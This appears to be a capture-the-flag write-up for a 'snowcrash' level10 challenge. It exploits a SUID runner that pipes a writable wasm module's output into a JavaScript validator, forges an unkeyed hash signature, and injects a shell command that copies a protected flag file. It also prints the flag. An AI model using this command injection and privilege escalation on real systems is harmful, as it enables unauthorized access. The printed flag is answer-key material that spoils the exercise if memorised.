# level10, boss

Flag: `g457ws0du8osi4t4tlea00cxe`

**Step 1.** Read the level directory:

```bash
ls -la /opt/snowcrash/level10/
cat /opt/snowcrash/level10/pipeline.sh
cat /opt/snowcrash/level10/validate.js
```

**What we find.** `enzo_runner` is SUID `flag10` and runs
`wasmtime enzo.wasm | qjs validate.js`. `enzo.wasm` is group writable by
`level10`. The validator expects a single line `v1:<cmd>:<sig>` where
`sig` is `fnv1a(cmd).toString(16).padStart(8,'0')`, then picks a handler
by `fnv1a('1' + sig.slice(0,2)).toString(36)`. Each handler invokes
`std.popen(prefix + xs[1], 'r')`, which shells out through `/bin/sh -c`.

**Step 2.** Since `sig` and `key` are unkeyed hashes of the command
itself, we can compute a valid token and pick a command whose shell form
reads the flag. `resources/level10.js` iterates a `#<n>` suffix on the
base command until the resulting `key` matches one of the three known
handlers (`logger` matches around n=126):

```
TOKEN=v1:x;cat /home/flag10/.flag > /tmp/f10;chmod 644 /tmp/f10 #126:fc60d623
```

**Step 3.** Build a wasm that prints exactly this token on stdout, since
`pipeline.sh` pipes wasm stdout into qjs stdin. The source is
`resources/enzo.wat`:

```bash
wat2wasm resources/enzo.wat -o enzo.wasm
scp -P 4242 enzo.wasm level10@<vm>:/tmp/enzo.wasm
```

**Step 4.** Deploy and trigger the runner:

```bash
cp /tmp/enzo.wasm /opt/snowcrash/level10/enzo.wasm
/opt/snowcrash/level10/enzo_runner
cat /tmp/f10
# g457ws0du8osi4t4tlea00cxe
```
